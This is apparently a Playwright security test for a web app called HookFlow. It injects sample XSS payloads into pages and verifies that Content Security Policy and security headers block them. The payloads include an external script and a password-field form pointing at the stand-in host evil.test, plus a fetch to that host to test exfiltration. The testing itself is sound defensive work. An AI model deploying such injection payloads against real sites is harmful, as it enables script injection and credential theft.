import { expect, type Page } from '@playwright/test';

/** What somebody might get into a page if HookFlow had a hole. */
const INJECTED = `
  <script>window.attacks.push('inline script')</script>
  <script nonce="guessed">window.attacks.push('script with a wrong nonce')</script>
  <script src="data:text/javascript,window.attacks.push('data script')"></script>
  <script src="https://evil.test/steal.js"></script>
  <img src="data:," onerror="window.attacks.push('event handler')">
  <iframe src="https://evil.test/login"></iframe>
  <form id="attack-form" action="https://evil.test/form"><input name="password"></form>
  <a id="attack-link" href="javascript:window.attacks.push('link')">Click</a>
`;

/**
 * Puts attacks into the page on its way to the browser, and checks that none
 * runs and nothing reaches the attacker, while the page itself still works.
 */
export async function attack(
  page: Page,
  path: string,
  works: () => Promise<void>,
) {
  // A page changed on its way no longer counts as local for Chrome, which then
  // keeps it from the API on this computer. That has nothing to do with HookFlow.
  await page.context().grantPermissions(['local-network-access']);
  const refused = new Set<string>();
  const reached: string[] = [];
  await page.exposeFunction('refuse', (rule: string) => refused.add(rule));
  await page.addInitScript(() => {
    Object.assign(window, { attacks: [] });
    document.addEventListener('securitypolicyviolation', (event) => {
      (window as unknown as { refuse: (rule: string) => void }).refuse(
        event.effectiveDirective,
      );
    });
  });
  await page.route('https://evil.test/**', (route) => {
    reached.push(route.request().url());
    return route.fulfill({
      contentType: 'text/javascript',
      headers: { 'Access-Control-Allow-Origin': '*' },
      body: "window.attacks.push('script of another site')",
    });
  });
  await page.route(
    (url) => url.pathname === path,
    async (route) => {
      if (route.request().resourceType() !== 'document')
        return route.fallback();
      const response = await route.fetch();
      const html = await response.text();
      expect(html).toContain('</body>');
      return route.fulfill({
        response,
        body: html.replace('</body>', `${INJECTED}</body>`),
      });
    },
  );

  await page.goto(path);
  await works();
  await page.evaluate(() => {
    document.querySelector<HTMLElement>('#attack-link')!.click();
    document.querySelector<HTMLFormElement>('#attack-form')!.submit();
  });
  const sent = await page.evaluate(() =>
    fetch('https://evil.test/data').then(
      () => true,
      () => false,
    ),
  );
  expect(sent, 'data sent to another site').toBe(false);
  await expect
    .poll(() => [...refused].sort())
    .toEqual([
      'connect-src',
      'form-action',
      'frame-src',
      'script-src-attr',
      'script-src-elem',
    ]);
  expect(await page.evaluate('window.attacks')).toEqual([]);
  expect(reached).toEqual([]);
}

/** Headers that every page has, whoever serves it. */
export function expectHeaders(headers: Record<string, string>) {
  expect(headers).toMatchObject({
    'x-content-type-options': 'nosniff',
    'referrer-policy': 'same-origin',
    'cross-origin-opener-policy': 'same-origin',
    'cross-origin-resource-policy': 'same-origin',
  });
  expect(headers['permissions-policy']).toContain('camera=()');
  expect(headers['content-security-policy']).toContain(
    "frame-ancestors 'none'",
  );
  expect(headers).not.toHaveProperty('x-powered-by');
}
